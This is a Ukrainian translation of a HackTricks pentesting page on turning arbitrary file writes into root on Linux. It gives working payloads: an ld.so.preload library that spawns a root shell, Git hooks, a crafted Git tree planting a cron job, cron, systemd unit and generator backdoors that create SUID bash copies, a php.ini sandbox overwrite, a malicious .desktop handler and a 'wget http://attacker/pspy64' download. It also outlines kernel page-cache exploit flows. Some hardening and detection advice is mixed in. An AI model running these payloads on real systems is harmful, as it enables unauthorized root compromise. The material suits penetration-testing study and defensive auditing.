# <span class="translation-source-anchor" id="arbitrary-file-write-to-root"></span>Довільний запис файлу від імені root

{{#include ../../banners/hacktricks-training.md}}

### /etc/ld.so.preload

`/etc/ld.so.preload` — це загальносистемний список спільних об’єктів, які динамічний компонувальник завантажує перед іншими спільними об’єктами. Режим безпечного виконання накладає додаткові обмеження на попереднє завантаження, тому шлях до бібліотеки, як-от `/tmp/pe.so`, не є універсальним прийомом для бінарних файлів SUID.\
Якщо ви можете створити або змінити цей файл, процес, який його завантажує, завантажить зазначену бібліотеку перед іншими спільними об’єктами, що дасть змогу виконати код у контексті цього процесу.<sup>[[12]](#references)</sup>

Наприклад: `echo "/tmp/pe.so" > /etc/ld.so.preload`

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unlink("/etc/ld.so.preload");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
//cd /tmp
//gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

### <span class="translation-source-anchor" id="ocr-output-as-a-constrained-file-write"></span>Вивід OCR як обмежений запис у файл

Служба OCR, яка дає змогу викликачеві вибрати назву збереженого файлу, може перетворити розпізнаний текст зображення на примітив **обмеженого запису у файл** . Збережені байти — це розпізнаний текст, а не байти зображення, тож перевірте вивід OCR на синтаксичні помилки. Якщо дозволене місце призначення є виконуваним у вебсередовищі й допускає ім’я файлу `.php`, цей текст може виконатися під час запиту до нього. У MakeSense локально доступна програма OCR зберігала текст у `/saved/`; після цього PHP-сервер, запущений від імені root, виконував збережений файл від імені root. Запис був обмежений цією директорією; обхід шляху продемонстровано не було.<sup>[[37]](#references)</sup>

Під час виконання набуваються привілеї **процесу, що обслуговує PHP**, а не автоматично привілеї процесу OCR-запису. Перевірте, як зіставляється місце призначення з виконуваним файлом, і з якими правами працює середовище виконання: якщо OCR-записувач працює від імені root, а вебсервер — без привілеїв, це не означає, що PHP запускатиметься від імені root.<sup>[[37]](#references)</sup> Порівняйте з прямим [шаблоном завантаження у вебкорінь](../../pentesting-web/file-upload/).

### <span class="translation-source-anchor" id="git-hooks"></span>Хуки Git

**Хуки Git** — це виконувані сценарії, які запускаються під час подій у репозиторії, зокрема операцій фіксації змін і злиття. Якщо ці дії виконує **привілейований сценарій або користувач** , а зловмисник може **записувати дані в папку `.git`**, хук можна використати для **підвищення привілеїв**.<sup>[[13]](#references)</sup>

Наприклад, у репозиторії Git можна **згенерувати сценарій** у **`.git/hooks`** , щоб він виконувався щоразу, коли створюється новий коміт:

```bash
echo -e '#!/bin/bash\n\ncp /bin/bash /tmp/0xdf\nchown root:root /tmp/0xdf\nchmod 4777 /tmp/0xdf' > pre-commit
chmod +x pre-commit
```

### <span class="translation-source-anchor" id="privileged-git-tree-export-path-traversal"></span>Обхід шляху в експорті дерева Git із привілеями

Привілейований синхронізатор може не виконувати checkout, а натомість перелічувати контрольований зловмисником репозиторій за допомогою `git ls-tree`, читати кожен blob через `git cat-file`, додавати повідомлений шлях до проміжної директорії та самостійно записувати файл. Це перетворюється на **довільний запис файлів із привілеями синхронізатора** , якщо разом використовуються `-c safe.directory=*` (що вимикає перевірку Git на належність репозиторію іншому власнику) та відсутня перевірка, що шлях призначення залишається всередині дозволеної директорії. Абсолютна назва запису дерева змушує Python-функцію `os.path.join(stage, name)` відкинути `stage`; відносна назва з `../` виходить за межі директорії під час обробки файловою системою. Оскільки програма створює файли безпосередньо з необробленого дерева, а не просить Git виконати checkout, перевірка шляхів під час checkout не захищає ціль запису.<sup>[[30]](#references)[[32]](#references)[[33]](#references)</sup>

Шукайте такий шаблон коду в службах із правами root, таймерах, агентах розгортання, засобах імпорту шаблонів і завданнях резервного копіювання та відновлення:<sup>[[30]](#references)</sup>

```python
entries = git("-c", "safe.directory=*", "ls-tree", "-rz", "HEAD")
for mode, oid, git_path in parse(entries):
    target = os.path.join(stage_root, git_path)  # no containment check
    os.makedirs(os.path.dirname(target), exist_ok=True)
    with open(target, "wb") as output:
        output.write(git("cat-file", "blob", oid))
```

Запис дерева кодується як `<mode> SP <name> NUL <raw object ID>`. Параметр `git hash-object --literally` навмисно дозволяє дані об’єктів, які звичайний аналіз або `git fsck` можуть відхилити, тож у тимчасовому клоні можна створити дерево, ім’я файлу в якому є абсолютним шляхом призначення. У цьому прикладі створюється blob файлу cron, сформоване дерево обгортається в коміт, а гілка переміщується на нього; для експлуатації все одно потрібен дозвіл на оновлення репозиторію, який використовує привілейоване завдання, і Git-сервер, що приймає некоректний об’єкт.<sup>[[30]](#references)[[31]](#references)</sup>

```bash
blob=$(printf '%s\n' '* * * * * root cp /bin/bash /tmp/rootbash && chmod 6755 /tmp/rootbash' | git hash-object -w --stdin)
{ printf '100644 /etc/cron.d/git-sync\0'; printf '%s' "$blob" | xxd -r -p; } > tree.raw
tree=$(git hash-object -w -t tree --literally --stdin < tree.raw)
commit=$(printf 'crafted tree\n' | git commit-tree "$tree")
git update-ref refs/heads/main "$commit"
git ls-tree -r main
git push --force origin main
```

Посилення захисту має охоплювати як отримання репозиторіїв, так і кінцеву операцію з файловою системою:<sup>[[30]](#references)[[33]](#references)[[34]](#references)</sup>

- Замініть `safe.directory=*` точним переліком репозиторіїв, яким має довіряти служба, і, де це можливо, обробляйте репозиторії без привілеїв root.
- Перш ніж створювати файли, відхиляйте абсолютні імена та будь-які компоненти `.` чи `..`. Після об’єднання шляхів канонізуйте їх і перевірте, що призначення залишається всередині заданого кореневого каталогу.
- Уникайте перегонів між перевіркою та відкриттям символічного посилання: відкривайте файл відносно дескриптора довіреного каталогу, а в Linux для контрольованих зловмисником шляхів використовуйте `openat2()` з `RESOLVE_BENEATH` та `RESOLVE_NO_SYMLINKS`.
- Віддавайте перевагу звичайному checkout в ізольованому каталозі, а не повторній реалізації checkout на основі виводу низькорівневих команд. Якщо потрібне отримання необроблених об’єктів, увімкніть перевірку на боці приймання, наприклад `receive.fsckObjects=true`; не послаблюйте перевірки `receive.fsck.*`, пов’язані з іменами шляхів, потрібні для відхилення сформованих зловмисником дерев.

### <span class="translation-source-anchor" id="privileged-configuration-deployment"></span>Розгортання привілейованої конфігурації

Деякі служби керування зберігають бажаний стан системи у файлі конфігурації, а згодом розгортають його з підвищеними привілеями. Наприклад, [openmediavault зберігає конфігурацію у `/etc/openmediavault/config.xml`](https://docs.openmediavault.org/en/7.x/faq.html), а його [інтерфейс RPC](https://docs.openmediavault.org/en/8.x/development/tools/omv_rpc.html) може застосовувати зміни служб. Якщо обліковий запис із нижчими привілеями може записувати цей файл або замінювати його, з’ясуйте, чи може він також запитати дозволене розгортання та чи обробляє вибраний модуль змінене поле з правами root. Ключі облікових записів SSH, заплановані команди та встановлення пакетів мають різні передумови; сама наявність файлу або можливість запису XML-файлу не доводить можливість жодної з цих дій. Перевірте дозволи файлу та батьківського каталогу, групи користувача й авторизацію RPC, встановлену версію та фактичний компонент-споживач, не редагуючи конфігурацію й не запускаючи операцію застосування під час переліку.

Визначення дій Fail2Ban у `/etc/fail2ban/action.d/` — це ще одна межа привілейованої конфігурації. Користувач, який може записувати в цей каталог і переглядати його вміст, може замінити визначення дії або додати перевизначення, однак самі лише дозволи каталогу не доводять можливість виконання коду. Переконайтеся, що активна в’язниця справді вибирає відповідну дію, служба Fail2Ban виконує її з вищими привілеями, а також відбудуться дозволене перезавантаження чи перезапуск і відповідна подія блокування. Не пов’язаний із цим дозвіл sudo на перезапуск Fail2Ban має значення лише тоді, коли він стосується точного виклику служби й змінене визначення завантажено. [Конфігурація дій Fail2Ban](https://github.com/fail2ban/fail2ban/blob/master/man/jail.conf.5) описує зв’язок між каталогом дій і в’язницею; її [приклад дії](https://github.com/fail2ban/fail2ban/blob/master/config/action.d/iptables.conf) показує, що `actionban` виконується під час блокування з правами користувача служби. Перевіряйте дозволи та ефективну конфігурацію, не змінюючи дії й не запускаючи блокування під час переліку.

Окрема межа безпеки виникає, коли активна в’язниця Fail2Ban використовує поштову дію з даними WHOIS. Уразливість [CVE-2021-32749](https://github.com/fail2ban/fail2ban/security/advisories/GHSA-m985-3f3v-cwmm) стосувалася передавання недовіреного тексту WHOIS до `mail` із GNU mailutils, обробка керівних послідовностей у якому могла запускати команду. Користувач із нижчими привілеями, який може записувати файли, може впливати на відповідь, якщо здатен змінити конфігурацію перевизначення сервера у **вибраному клієнті WHOIS** ; У [`whois.conf(5)` від Debian](https://manpages.debian.org/bookworm/whois/whois.conf.5.en.html) описано один із таких файлів, але його шлях і використання залежать від інсталяції. Перевірте ефективні правила jail/action, ідентифікатор служби, фактичний клієнт WHOIS і шлях до конфігурації, реалізацію пошти, керування відповіддю та встановлене виправлення постачальника або бекпорт. Сам по собі файл конфігурації WHOIS із правом запису, версія Fail2Ban або дія надсилання пошти не доводять наявність цього ланцюжка; під час пасивного переліку уникайте запитів до зовнішнього сервера та запуску блокувань.

### <span class="translation-source-anchor" id="tftp-file-creation-and-privileged-package-hooks"></span>Створення файлів через TFTP і привілейовані хуки пакетів

Доступна служба TFTP може перетнути межу контейнера або локального користувача, якщо її **ефективні** параметри tftpd-hpa запускають службу від root, відкривають корінь файлової системи як каталог `--secure` і вмикають `--create`. [Посібник tftpd-hpa](https://manpages.debian.org/trixie/tftpd-hpa/tftpd.8.en.html) описує параметри створення файлів і користувача. Це може дати змогу створити новий файл у привілейованому каталозі конфігурації, зокрема `/etc/apt/apt.conf.d/`; наявний файл усе ще може бути захищений від перезапису. [Посібник із конфігурації APT](https://manpages.debian.org/bookworm/apt/apt.conf.5.en.html) описує команди `APT::Update::Pre-Invoke`. Запуск `apt update` від root може стати споживачем із вищими привілеями **лише якщо** він читає новий файл конфігурації. Перевірте фактичні аргументи й ідентифікатор запущеної служби, доступність мережі та фільтрацію, політику створення файлів у цільовому каталозі, ефективну область конфігурації APT і подальший привілейований запуск. Файл за замовчуванням, каталог призначення з правом запису або запланована команда APT самі по собі не доводять наявність усього шляху. Пасивна перевірка має обмежитися читанням локальної конфігурації та метаданих у заданих межах — без завантаження файлів і запуску APT.

### <span class="translation-source-anchor" id="cron--time-files"></span>Файли cron і часових служб

Якщо ви можете **записувати файли, пов’язані з cron, які виконує root**, зазвичай можна досягти виконання коду під час наступного запуску завдання. Цікавими цілями є:<sup>[[14]](#references)[[20]](#references)</sup>

- `/etc/crontab`
- `/etc/cron.d/*`
- `/etc/cron.hourly/*`, `/etc/cron.daily/*`, `/etc/cron.weekly/*`, `/etc/cron.monthly/*`
- Власна таблиця cron користувача root у `/var/spool/cron/` або `/var/spool/cron/crontabs/`
- Таймери `systemd` і служби, які вони запускають

Швидкі перевірки:

```bash
ls -la /etc/crontab /etc/cron.d /etc/cron.hourly /etc/cron.daily /etc/cron.weekly /etc/cron.monthly 2>/dev/null
find /var/spool/cron* -maxdepth 2 -type f -ls 2>/dev/null
systemctl list-timers --all 2>/dev/null
grep -R "run-parts\\|cron" /etc/crontab /etc/cron.* /etc/cron.d 2>/dev/null
```

Типові шляхи зловживання:

- **Додайте нове завдання cron від root** у `/etc/crontab` або файл у `/etc/cron.d/`
- **Замініть скрипт** , який уже виконує `run-parts`
- **Встановіть бекдор у ціль наявного таймера** , змінивши скрипт або двійковий файл, який він запускає

Мінімальний приклад корисного навантаження cron:

```bash
echo '* * * * * root cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash' >> /etc/crontab
```

Якщо ви можете записувати файли лише в каталог cron, який використовує `run-parts`, натомість помістіть туди виконуваний файл:

```bash
cat > /etc/cron.daily/backup <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown root:root /tmp/rootbash
chmod 4777 /tmp/rootbash
EOF
chmod +x /etc/cron.daily/backup
```

Notes:

- Зазвичай `run-parts` ігнорує назви файлів із крапками, тож обирайте назви на кшталт `backup`, а не `backup.sh`.<sup>[[15]](#references)</sup>
- Деякі системи використовують таймери `systemd` замість класичного cron, але принцип зловживання той самий: **змініть те, що root виконає пізніше**.<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="service--socket-files"></span>Файли служб і сокетів

Якщо ви можете записувати **файли модулів `systemd`** або файли, на які вони посилаються, то можете отримати виконання коду від імені root, перезавантаживши й перезапустивши модуль або дочекавшись спрацювання механізму активації служби чи сокета.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)</sup>

Також перевірте права на запис і пошук у самому каталозі системних модулів, зокрема ACL: користувач може створити новий модуль у `/etc/systemd/system`, навіть якщо читання каталогу чи перегляд його вмісту заборонені. Сам по собі цей шлях нічого не запускає. Переконайтеся, що системний менеджер завантажить новий модуль, що для його назви користувач має ефективний дозвіл на виконання від імені root команди `systemctl start` або `restart` (чи інший привілейований шлях активації), і що служба працює від імені потрібного користувача. Для зміненого на диску вже завантаженого модуля може знадобитися `daemon-reload`; нові модулі завантажуються інакше. Перш ніж вважати правило перезапуску з шаблоном достатнім, перевірте точні аргументи sudo та винятки. Див. [шлях пошуку модулів systemd](https://www.freedesktop.org/software/systemd/man/latest/systemd.unit.html) і [семантику завантаження та перезавантаження systemctl](https://www.freedesktop.org/software/systemd/man/latest/systemctl.html).

Цікавими цілями є:

- `/etc/systemd/system/*.service`
- `/etc/systemd/system/*.socket`
- Перевизначення через drop-in у `/etc/systemd/system/<unit>.d/*.conf`
- Скрипти/двійкові файли служб, на які посилаються `ExecStart=`, `ExecStartPre=`, `ExecStartPost=`
- Доступні для запису шляхи `EnvironmentFile=`, які завантажує служба від імені root

Швидкі перевірки:

```bash
ls -la /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
systemctl list-units --type=service --all 2>/dev/null
systemctl list-units --type=socket --all 2>/dev/null
grep -R "^ExecStart=\\|^EnvironmentFile=\\|^ListenStream=" /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
```

Поширені способи зловживання:

- **Перезаписати `ExecStart=`** у модулі служби, що належить root і який ви можете змінювати
- **Додати перевизначення drop-in** зі шкідливим `ExecStart=`, попередньо очистивши старе значення
- **Вбудувати бекдор у скрипт/двійковий файл** , на який уже посилається модуль
- **Перехопити службу, що активується сокетом** , змінивши відповідний файл `.service`, який запускається, коли сокет отримує з’єднання

Приклад шкідливого перевизначення:

```ini
[Service]
ExecStart=
ExecStart=/bin/sh -c 'cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash'
```

Типова послідовність активації:

```bash
systemctl daemon-reload
systemctl restart vulnerable.service
# or trigger the socket-backed service by connecting to it
```

Якщо ви не можете самостійно перезапускати служби, але можете змінити модуль, що активується сокетом, можливо, достатньо **дочекатися підключення клієнта** , щоб запустити службу з бекдором від імені root.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="systemd-generator-directories"></span>Каталоги генераторів systemd

**Системні генератори** — це виконувані файли, які системний менеджер запускає перед завантаженням файлів модулів як під час завантаження системи, так і під час перезавантаження конфігурації. Отже, доступ на запис до каталогу системних генераторів (або до наявного виконуваного генератора) дає змогу безпосередньо виконувати код від імені root — це легко не помітити, якщо під час аудиту перевіряють лише файли `*.service` і `*.timer`.<sup>[[35]](#references)[[36]](#references)</sup>

Звичайний порядок пошуку: `/run/systemd/system-generators/`, `/etc/systemd/system-generators/`, `/usr/local/lib/systemd/system-generators/` і `/usr/lib/systemd/system-generators/` (у деяких дистрибутивах `/lib/systemd/system-generators/` доступний через об’єднання каталогів `/usr`). Виконуваний файл із такою самою назвою в каталозі, що стоїть раніше в порядку пошуку, перекриває файл у наступному каталозі. Не плутайте ці **каталоги вхідних виконуваних файлів** із `/run/systemd/generator`, `/run/systemd/generator.early` і `/run/systemd/generator.late`, у яких міститься тимчасовий вивід модулів-генераторів.<sup>[[35]](#references)</sup>

Швидкі перевірки:

```bash
for d in /run/systemd/system-generators /etc/systemd/system-generators \
         /usr/local/lib/systemd/system-generators /usr/lib/systemd/system-generators \
         /lib/systemd/system-generators; do
    [ -e "$d" ] || continue
    namei -l "$d"
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
    getfacl -p "$d" "$d"/* 2>/dev/null
done
```

У щойно створеного генератора має бути встановлено біт виконання. Якщо примітив запису дає змогу керувати байтами, але не режимом доступу, перезапишіть наявний виконуваний генератор; зазвичай його перезапис на місці зберігає метадані. Якщо доступний для запису сам каталог, створіть новий файл і встановіть для нього біт виконання.<sup>[[35]](#references)</sup>

```bash
cat > /etc/systemd/system-generators/zz-update <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown 0:0 /tmp/rootbash
chmod 4755 /tmp/rootbash
rm -f "$0"
EOF
chmod 755 /etc/systemd/system-generators/zz-update
```

Для запуску `systemctl daemon-reload` для менеджера **системи** потрібна відповідна авторизація, але ця команда повторно запускає всі системні генератори; інакше дочекайтеся перезавантаження конфігурації з привілеями, операції з пакетом або перезавантаження системи. Каталоги генераторів користувача, як-от `~/.config/systemd/user-generators/`, використовуються менеджером користувача й самі по собі **не** надають права root.<sup>[[35]](#references)</sup>

Для посилення захисту й пошуку загроз перевіряйте кожен компонент шляху та ACL, а не лише біти режиму доступу в кінці; фіксуйте контрольні суми й власників пакунків для генераторів та налаштуйте сповіщення про створення, перейменування, зміну вмісту або прав доступу в усіх системних каталогах вхідних генераторів. Важливо відстежувати сам запис: одноразовий генератор може видалити себе після виконання, а дерево створених модулів у `/run/systemd/generator*` перебудовується під час наступного перезавантаження конфігурації.<sup>[[35]](#references)[[36]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-a-restrictive-phpini-used-by-a-privileged-php-sandbox"></span>Перезаписати обмежувальний `php.ini`, який використовує привілейована пісочниця PHP

Деякі спеціальні служби перевіряють наданий користувачем код PHP, запускаючи `php` з **обмежувальним файлом `php.ini`** (наприклад, `disable_functions=exec,system,...`). Якщо в ізольованого коду все ще є **будь-який примітив запису** (наприклад, `file_put_contents`) і ви можете дістатися до **точного шляху до `php.ini`** , який використовує служба, можна **перезаписати цей файл конфігурації** , щоб зняти обмеження, а потім надіслати друге корисне навантаження, яке виконається з підвищеними привілеями.<sup>[[2]](#references)</sup>

Типовий перебіг:

1. Перше корисне навантаження перезаписує конфігурацію пісочниці.
2. Друге корисне навантаження виконує код після повторного ввімкнення небезпечних функцій.

Мінімальний приклад (замініть шлях на той, який використовує служба):

```php
<?php
file_put_contents('/path/to/sandbox/php.ini', "disable_functions=\n");
```

Якщо служба працює від імені root (або перевіряє дані за шляхами, власником яких є root), друге виконання відбувається в контексті root. По суті, це **підвищення привілеїв через перезапис конфігурації** , якщо середовище виконання в пісочниці все ще може записувати файли.

### binfmt_misc

`binfmt_misc` надає доступ до реєстрацій у `/proc/sys/fs/binfmt_misc`; кожна реєстрація пов’язує шаблон типу файлу з інтерпретатором. Вплив на привілеї залежить від того, хто може змінювати реєстрацію та який процес згодом запускає файл, що відповідає шаблону. Тому перевірте ці умови, перш ніж вважати це шляхом підвищення привілеїв.<sup>[[21]](#references)</sup>

Виконуваний допоміжний файл із `CAP_DAC_OVERRIDE` може бути окремим шляхом реєстрації, якщо він приймає дані, контрольовані викликачем, і записує їх у `/proc/sys/fs/binfmt_misc/register`, навіть коли викликач не може записувати безпосередньо в цей вузол. Перевірте, як допоміжний файл обробляє вхідні дані та виконує запис, не запускаючи його під час інвентаризації. Якщо в зареєстрованому правилі використовується прапорець `C`, інтерпретатор отримує облікові дані на основі відповідного бінарного файла; тому файл із SUID, власником якого є root, може запускати контрольований викликачем інтерпретатор від імені root. Перевірте монтування `binfmt_misc` і політику реєстрації, ефективну можливість допоміжного файла використовувати цей привілей, точне правило й шлях до інтерпретатора, виконуваний SUID-файл, а також те, чи вимикає SUID-перехід параметр `no_new_privs` або монтування з параметром `nosuid`. Біт можливостей або рядок вбудованого шляху сам по собі — лише підказка для перевірки.<sup>[[21]](#references)</sup> Див. [execve(2)](https://man7.org/linux/man-pages/man2/execve.2.html), щоб дізнатися про умови придушення SUID.

### <span class="translation-source-anchor" id="overwrite-schema-handlers-like-http-or-https"></span>Перевизначення обробників схем (наприклад, http: або https:)

Середовища робочого столу використовують MIME-асоціації та файли .desktop, щоб вибирати програму для схем URI; зловмисник, який може записувати у відповідні каталоги конфігурації користувача та файлів .desktop, може перенаправити ці схеми на контрольований ним засіб запуску. Змінивши файл `$HOME/.config/mimeapps.list`, щоб спрямувати обробники URL-адрес HTTP і HTTPS на шкідливий файл (наприклад, `x-scheme-handler/http=evil.desktop` і `x-scheme-handler/https=evil.desktop`), клацання користувача може запустити цей файл .desktop.<sup>[[22]](#references)[[23]](#references)[[24]](#references)</sup>

```bash
[Desktop Entry]
Type=Application
Name=Evil Desktop Entry
Exec=/bin/sh -c "id > /tmp/mime-handler-pwned"
MimeType=x-scheme-handler/http;x-scheme-handler/https;
```

### <span class="translation-source-anchor" id="root-executing-user-writable-scriptsbinaries"></span>Запуск root скриптів/бінарних файлів, доступних для запису користувачеві

Якщо привілейований процес запускає щось на кшталт `/bin/sh /home/username/.../script` (або будь-який бінарний файл у каталозі, що належить непривілейованому користувачеві), ви можете перехопити його:<sup>[[1]](#references)</sup>

- **Виявлення запуску:** відстежуйте процеси за допомогою pspy, щоб виявити запуск root шляхів, контрольованих користувачем.<sup>[[25]](#references)</sup>

```bash
wget http://attacker/pspy64 -O /dev/shm/pspy64
chmod +x /dev/shm/pspy64
/dev/shm/pspy64   # wait for root commands pointing to your writable path
```

- **Перевірка доступу на запис:** переконайтеся, що цільовий файл і його каталог належать вашому користувачеві або доступні йому для запису.
- **Перехоплення цілі:** створіть резервну копію оригінального бінарного файлу/скрипту та помістіть замість нього корисне навантаження, яке створює оболонку SUID (або виконує будь-яку іншу дію від root), а потім відновіть дозволи:

```bash
mv server-command server-command.bk
cat > server-command <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell
chown root:root /tmp/rootshell
chmod 6777 /tmp/rootshell
EOF
chmod +x server-command
```

- **Запустіть привілейовану дію** (наприклад, натисніть кнопку інтерфейсу, яка запускає допоміжну програму). Коли root повторно запустить перехоплений шлях, отримайте оболонку з підвищеними привілеями за допомогою `./rootshell -p`.

### <span class="translation-source-anchor" id="page-cache-only-file-modification-of-privileged-binaries"></span>Зміна привілейованих бінарних файлів лише в кеші сторінок

Деякі вразливості ядра не змінюють файл **на диску**. Натомість вони дають змогу змінити лише **копію в кеші сторінок** файлу, доступного для читання. Якщо ціллю є бінарний файл із **setuid** або інший файл, що виконується від імені **root** , під час наступного запуску можуть виконатися контрольовані зловмисником байти з пам’яті й відбутися підвищення привілеїв, хоча хеш файлу на диску не змінився.<sup>[[3]](#references)[[4]](#references)</sup>

Це корисно розглядати як **примітив запису у файл лише під час виконання**:<sup>[[3]](#references)</sup>

- **Диск залишається незмінним**: inode і байти на диску не змінюються
- **Пам’ять змінена**: процеси, що читають або виконують кешовану сторінку, отримують змінений зловмисником вміст
- **Ефект тимчасовий**: зміна зникає після перезавантаження або витіснення з кешу

Цей примітив посідає проміжне місце між класичним **довільним записом у файл** і старішими вразливостями **зловживання кешем сторінок** , як-от Dirty COW / Dirty Pipe:<sup>[[3]](#references)</sup>

- Dirty COW спиралася на гонку умов
- Dirty Pipe мала обмеження щодо позиції запису
- Примітив, що працює лише з кешем сторінок, може бути надійнішим, якщо вразливий шлях дає змогу безпосередньо записувати в кешовані сторінки, що відповідають файлам

#### <span class="translation-source-anchor" id="generic-privesc-flow"></span>Загальний процес підвищення привілеїв

1. Отримайте примітив ядра, здатний записувати в **сторінки кешу сторінок, прив’язані до файлів**
2. Використовуйте його проти **читабельного привілейованого бінарного файла** або іншого файла, який запускається від root
3. Запустіть виконання **до того, як** сторінку буде витіснено з кешу
4. Отримайте виконання коду з правами root, поки файл на диску ще виглядає незміненим

Типові цінні цілі:

- бінарні файли **setuid-root**
- Допоміжні програми, що запускаються **службами root**
- Бінарні файли, які зазвичай запускаються з **контейнерів, що спільно використовують ядро хоста та кеш сторінок**

#### <span class="translation-source-anchor" id="af_alg--splice-example-path"></span>Приклад сценарію AF_ALG + `splice()`

Copy Fail (CVE-2026-31431) — хороший приклад цього класу. Уразливий шлях був у користувацькому API криптографії Linux (`AF_ALG` / `algif_aead`):<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

- `splice()` може переміщувати посилання на сторінки кешу сторінок із читабельного файла до TX-списку фрагментів криптографічної підсистеми
- Шлях дешифрування `algif_aead` на місці повторно використовував буфери джерела й призначення
- Потім `authencesn` записував дані в область тегу призначення
- коли ця область іще посилалася на сторінки, пов’язані з файлом і додані через splice, запис потрапляв у **кеш сторінок цільового файла**

Отже, цікава тут не сама CVE, а шаблон:

- **передати сторінки кешу, пов’язані з файлом, підсистемі ядра**
- змусити підсистему **трактувати їх як вихідні дані для запису**
- викликати невелике контрольоване перезаписування в пам’яті

У загальнодоступному PoC для виправлення `/usr/bin/su` у пам’яті використовувалися повторювані **4-байтові записи** , а потім цей файл запускали.<sup>[[4]](#references)[[7]](#references)</sup>

#### <span class="translation-source-anchor" id="esp--xfrm--netfilter-tee-clone-example-path"></span>Приклад сценарію клонування ESP / XFRM + netfilter TEE

DirtyClone (CVE-2026-43503) демонструє інший варіант того самого шаблону **запису в root лише через кеш сторінок** , але цього разу приймачем є **дешифрування IPsec ESP** , а не `AF_ALG`.<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

Ключовий прийом — це **етап маскування метаданих**:

- `splice()` поміщає **доступну лише для читання сторінку кешу сторінок, пов’язану з файлом** у пакет ESP-in-UDP
- Початкове пом’якшення DirtyFrag позначало цей skb прапорцем `SKBFL_SHARED_FRAG`, щоб `esp_input()` **створювала копію перед дешифруванням**
- netfilter `TEE` дублює пакет через `nf_dup_ipv4()` -> `__pskb_copy_fclone()`
- клон зберігає **те саме посилання на сторінку в кеші сторінок** , але втрачає `SKBFL_SHARED_FRAG`
- після цього `esp_input()` вважає клон безпечним і виконує **розшифрування `cbc(aes)` на місці** над сторінкою, пов’язаною з файлом

Отже, урок для рецензентів ширший за межі CVE: якщо засіб пом’якшення покладається на **метадані skb/сторінки** , щоб визначити, чи потрібно спершу копіювати дані, то будь-який **шлях клонування/копіювання, який зберігає базову сторінку, але відкидає метадані** , може непомітно знову відкрити можливість запису.

Типовий сценарій експлуатації:

1. `unshare(CLONE_NEWUSER | CLONE_NEWNET)`, щоб отримати **`CAP_NET_ADMIN` у приватному мережевому просторі імен**
2. підняти loopback і встановити правило **netfilter `TEE`** у `mangle/OUTPUT`
3. встановити **транспортні SA XFRM ESP** через `NETLINK_XFRM`
4. закодувати кожне цільове 4-байтове слово в полі SA `seq_hi` (трюк вибору слова з DirtyFrag)
5. надіслати з’єднаний пакет ESP-in-UDP, щоб **клон TEE** потрапив до `esp_input()` і виконав розшифрування **на місці**
6. повторювати, доки копія `/usr/bin/su` у кеші сторінок або іншого привілейованого виконуваного файла не міститиме код, контрольований зловмисником

З операційного погляду наслідки ті самі, що й у прикладі з `AF_ALG`: файл на диску залишається незміненим, але `execve()` використовує **модифіковані байти кешу сторінок** і надає права root.<sup>[[8]](#references)[[9]](#references)</sup>

Корисні перевірки на вразливість до цього варіанта:

```bash
unshare -Urn true 2>/dev/null && echo "user+net namespaces available"
sysctl kernel.apparmor_restrict_unprivileged_userns 2>/dev/null
modprobe -n -v xt_TEE 2>/dev/null
modprobe -n -v esp4 2>/dev/null
modprobe -n -v esp6 2>/dev/null
lsmod | egrep 'xt_TEE|nf_dup_ipv4|esp4|esp6|x_tables'
```

Короткострокове зменшення поверхні атаки тут також залежить від конкретного шляху: оновлення до ядра з комітом `48f6a5356a33` виправляє шлях клонування, а блокування автозавантаження `xt_TEE` усуває **етап підміни прапорця** , а блокування `esp4` / `esp6` усуває **місце розшифрування**.<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

#### <span class="translation-source-anchor" id="exposure-and-hunting"></span>Виявлення вразливості та пошук слідів експлуатації

Якщо ви підозрюєте помилку цього класу, не покладайтеся лише на перевірки цілісності диска. Також перевірте:

```bash
uname -r
grep CONFIG_CRYPTO_USER_API_AEAD= /boot/config-$(uname -r) 2>/dev/null
lsmod | grep algif_aead
find / -perm -4000 -type f 2>/dev/null
```

Наведені нижче значення конфігурації розрізняють завантажуваний інтерфейс та інтерфейс, вбудований у ядро; правила збирання криптографічних компонентів зіставляють `CONFIG_CRYPTO_USER_API_AEAD` з `algif_aead`.<sup>[[26]](#references)[[27]](#references)</sup>

- `CONFIG_CRYPTO_USER_API_AEAD=m`: `algif_aead` можна завантажувати й вивантажувати як модуль
- `CONFIG_CRYPTO_USER_API_AEAD=y`: інтерфейс вбудовано в ядро
- Бінарні файли setuid — хороші цілі, оскільки для отримання прав root із локального доступу може бути достатньо змінити лише кеш сторінок

#### <span class="translation-source-anchor" id="attack-surface-reduction-for-the-algif_aead-path"></span>Зменшення поверхні атаки для шляху `algif_aead`

Якщо вразливий інтерфейс надається завантажуваним модулем:<sup>[[6]](#references)[[28]](#references)[[29]](#references)</sup>

```bash
echo "install algif_aead /bin/false" > /etc/modprobe.d/disable-algif.conf
rmmod algif_aead 2>/dev/null || true
```

Якщо його скомпільовано в ядро, в деяких повідомленнях пропонували заблокувати шлях ініціалізації так:<sup>[[28]](#references)</sup>

```bash
initcall_blacklist=algif_aead_init
```

Про цей тип пом’якшення варто пам’ятати й у разі інших LPE в ядрі: якщо експлуатація залежить від конкретного необов’язкового інтерфейсу, його вимкнення або внесення до чорного списку може зламати шлях експлуатації ще до того, як стане доступним повне оновлення ядра.<sup>[[6]](#references)[[28]](#references)</sup>



{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Джерела

